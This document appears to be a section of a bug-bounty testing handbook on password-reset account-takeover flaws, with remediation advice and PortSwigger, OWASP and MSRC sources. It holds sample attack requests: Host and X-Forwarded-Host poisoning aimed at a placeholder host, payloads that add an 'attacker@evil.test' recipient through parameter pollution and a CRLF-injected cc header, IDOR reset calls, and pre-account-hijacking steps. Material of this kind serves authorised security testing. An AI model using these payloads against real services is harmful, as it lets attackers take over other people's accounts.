# Password-Reset Flaws

The highest-yield ATO surface in most programs: the reset flow hands out a credential
(a token or code) over an attacker-influenceable channel, and small binding/validation
mistakes let you redirect, predict, replay, or redirect-*to* that credential. Legend:
`‹…›` placeholder · `▸` technique · `⚑` gotcha · `★` high-signal. Foundation:
[PortSwigger — password reset poisoning](https://portswigger.net/web-security/host-header/exploiting/password-reset-poisoning)
and the [authentication "other mechanisms" labs](https://portswigger.net/web-security/authentication/other-mechanisms).

> Always test with two of **your own** accounts (A = attacker, B = victim) and a mailbox
> you control. The proof is: A ends up able to log in as B. Stop there.

---

## Map the reset flow first

```
/forgot  →  (send token/code to B's email/phone)  →  /reset?token=…  →  set new password  →  session?
```
Record for the target:
- [ ] Token **format** — length, charset, structure (JWT? UUID? counter? `md5(email)`?).
- [ ] Token **lifetime** — expiry, single-use, invalidated on new request / on use.
- [ ] **Binding** — is the token tied to the user, and is the *destination* of the link
      taken from the request (header/body) or from server config?
- [ ] **Side effects** — does reset log you in, mark email verified, or clear MFA (`07` H7)?
- [ ] Does completing reset **invalidate the old password and existing sessions** (`06`)?

---

## 1. Password-reset poisoning (the link points at you)

The app builds the reset URL from request-controlled input instead of a server-side
canonical hostname. The victim clicks a legit-looking link that carries the token to your
host.

**▸ Host-header poisoning ★.** The `Host` header feeds the link.
```http
POST /forgot-password HTTP/1.1
Host: ‹YOUR-HOST›
Content-Type: application/x-www-form-urlencoded

email=victim@example.com
```
Victim receives `https://‹YOUR-HOST›/reset?token=‹secret›`; when they click, your server
logs the token → you complete the reset.

**▸ `X-Forwarded-Host` poisoning ★.** `Host` is validated but a forwarded header is trusted
by the app or an upstream proxy/CDN.
```http
Host: target.com
X-Forwarded-Host: ‹YOUR-HOST›
```
⚑ Try the family when the obvious one is filtered: `X-Forwarded-Host`, `X-Host`,
`X-Forwarded-Server`, `X-Original-Host`, `Forwarded: host=`. *(owner's checklist §10.9–10.10)*

**▸ Other header / request-line tricks.** Duplicate `Host` (app reads the 2nd), absolute
URI in the request line (`POST https://‹YOUR-HOST›/forgot`), line-wrapped/injected `Host`,
or `Host: target.com:@‹YOUR-HOST›`.

**▸ Dangling-value / middleware poisoning.** PortSwigger's
[reset-poisoning-via-middleware lab](https://portswigger.net/web-security/host-header/exploiting/password-reset-poisoning):
an intermediary adds/overrides the host used for the link.

**▸ Blind confirmation.** If you can't see the email, use a Collaborator/OAST host as the
poisoned value and watch for the victim's click (and the token in the path). *(detection is
out-of-band — owner's checklist / PortSwigger)*

**Remediation to cite:** build links from a server-side canonical hostname; never from
`Host`/forwarded headers; validate `Host` at the edge.

---

## 2. Token leakage (read the token, don't earn it)

**▸ Token in the send-response.** The `/forgot` response body or headers contain the token/
code: `{"reset_token":"…"}`, `{"otp":123456}`, `X-Reset-Token:`. Just read it.
*(owner's checklist §2.1–2.2)*

**▸ Token in `Referer` to third parties.** The reset page loads analytics/ads/fonts → the
full reset URL (with token) leaks in the `Referer` header to those third parties. Also via
`window.open`/outbound links on the page.

**▸ Token in URL logged/cached.** Token in the URL lands in server logs, proxy logs, CDN
cache, browser history, or an `Referer`-forwarding redirect.

**▸ Token in client storage / source.** `localStorage`, hidden field, JS bundle, source
map. *(owner's checklist §2.3–2.5)*

---

## 3. Token predictability & lifecycle

**▸ Predictable token ★.** Token derived from guessable material — sequential counter,
timestamp, weak PRNG (`Math.random`), truncated UUID, `md5(email)`, `base64(user+time)`.
Generate two resets for your own accounts and diff the tokens for structure, then predict
the victim's.

**▸ No expiry.** A token issued hours/days ago still works — request, wait, reset.

**▸ Single-use not enforced (reuse) ★.** The same token resets more than once, or works
after you've already used it; lets you re-take an account you briefly touched.

**▸ Not invalidated on new request.** Requesting a new token leaves the old one valid
(multiple live tokens widen the brute window).

**▸ Short/low-entropy token → brute.** A 4–6 digit reset *code* with no rate limit is
brute-forceable exactly like an OTP (`05`, `08`). PortSwigger's
[reset broken-logic lab](https://portswigger.net/web-security/authentication/other-mechanisms/lab-password-reset-broken-logic)
shows a reset that doesn't even bind the token to the account.

**▸ Token not bound to user.** A valid token for account A also resets account B (the
server checks "is this a live token" but not "whose") — supply B's identifier with A's
token.

---

## 4. Request-parameter abuse (reset *to* the wrong place)

The most direct ATOs: the reset/confirm request carries the destination identity, and the
server trusts it.

**▸ Reset-to-arbitrary-email ★.** The "where to send / who to reset" value is in the
request. Keep the victim as the account but set the delivery/new value to you, or set the
account to the victim while logged in as you.
```http
POST /forgot  {"email":"victim@example.com","sendTo":"attacker@evil.test"}
POST /reset   {"user_id":"‹victim›","new_password":"NewPass123!"}      ← IDOR variant
```

**▸ Email array / duplicate parameter ★.** Supply two recipients; most mailers send to all.
```json
{"email":["victim@example.com","attacker@evil.test"]}
```
```
email=victim@example.com&email=attacker@evil.test        (HPP; parser-dependent)
email=victim@example.com%0a%0dcc:attacker@evil.test      (header/parameter injection)
```
*(owner's checklist §10.6–10.7, §4.5)*

**▸ Email with CC/BCC or carbon copy param.** `cc`, `bcc`, `email2`, `alternate_email`
fields smuggled in.

**▸ IDOR on the reset/confirm endpoint ★.** `user_id`/`account_id`/`token_id` in the
request → swap to the victim's while using your own valid token/flow. *(owner's checklist §9)*

**▸ Reset without current-password re-auth.** The "set new password" endpoint (or
change-password) doesn't require the current password or a fresh token → chain from any
session you obtain.

**▸ Reset race.** Race the single-use token/OTP, or race email-change-then-reset so the
token binds to the attacker's address mid-flow (owner's checklist §7.5; real pattern
HackerOne #3020733).

---

## 5. Pre-account-takeover (claim the account before the victim)

From the [Microsoft/Sudhodanan pre-hijacking research](https://msrc.microsoft.com/blog/2022/05/pre-hijacking-attacks)
(USENIX Security '22). The root cause is that the service lets an account be *used* or
*recovered* before the identifier is verified, so an attacker who acts first retains access
after the victim "creates" their account. Full cross-ref in `07` §H3; reset-adjacent
variants:

- **▸ Classic-federated merge.** Attacker registers B's email with a password (unverified);
  when B later signs up via SSO, the accounts merge and the attacker's password still works.
- **▸ Unexpired-email-change.** Attacker starts a change-email to a controlled address; the
  "confirm new email" link isn't invalidated when B resets the password → attacker confirms
  later and takes over.
- **▸ Unexpired-session.** Attacker creates the account and keeps a long-lived session that
  survives B's password reset (`06` F4).
- **▸ Trojan-identifier.** Attacker adds a secondary recovery email/phone they control; it
  survives B's takeover and reset.
- **▸ Non-verifying-IdP.** Mirror of classic-federated: the IdP doesn't verify email, so the
  attacker's federated login lands in B's account.

Proof: do the pre-action with A, "hand over" the account to B (you register/verify as B),
then show A still gets in or can recover it.

---

## Reset-flaw triage checklist

- [ ] Two of your own accounts; the token/code for B ends up usable by A.
- [ ] Which class: poisoning / leak / predictability / lifecycle / request-param / pre-ATO.
- [ ] Exact request(s) + the raw email or OAST hit showing the token's destination.
- [ ] Proof A logged in as B (or set B's password), from a clean session, 3×.
- [ ] Note side effects (reset also verified email / cleared MFA / left old sessions alive).
- [ ] Remediation: canonical server-side link host; single-use, short-TTL, high-entropy,
      user-bound tokens; re-auth for identifier changes; confirm the *new* address;
      invalidate old tokens/sessions on reset.

Sources: [PortSwigger password reset poisoning](https://portswigger.net/web-security/host-header/exploiting/password-reset-poisoning),
[PortSwigger reset broken-logic lab](https://portswigger.net/web-security/authentication/other-mechanisms/lab-password-reset-broken-logic),
[MSRC pre-hijacking](https://msrc.microsoft.com/blog/2022/05/pre-hijacking-attacks),
[OWASP WSTG — Host Header Injection](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Injection_Testing/17-Testing_for_Host_Header_Injection),
[Acunetix — password reset poisoning](https://www.acunetix.com/blog/articles/password-reset-poisoning/).
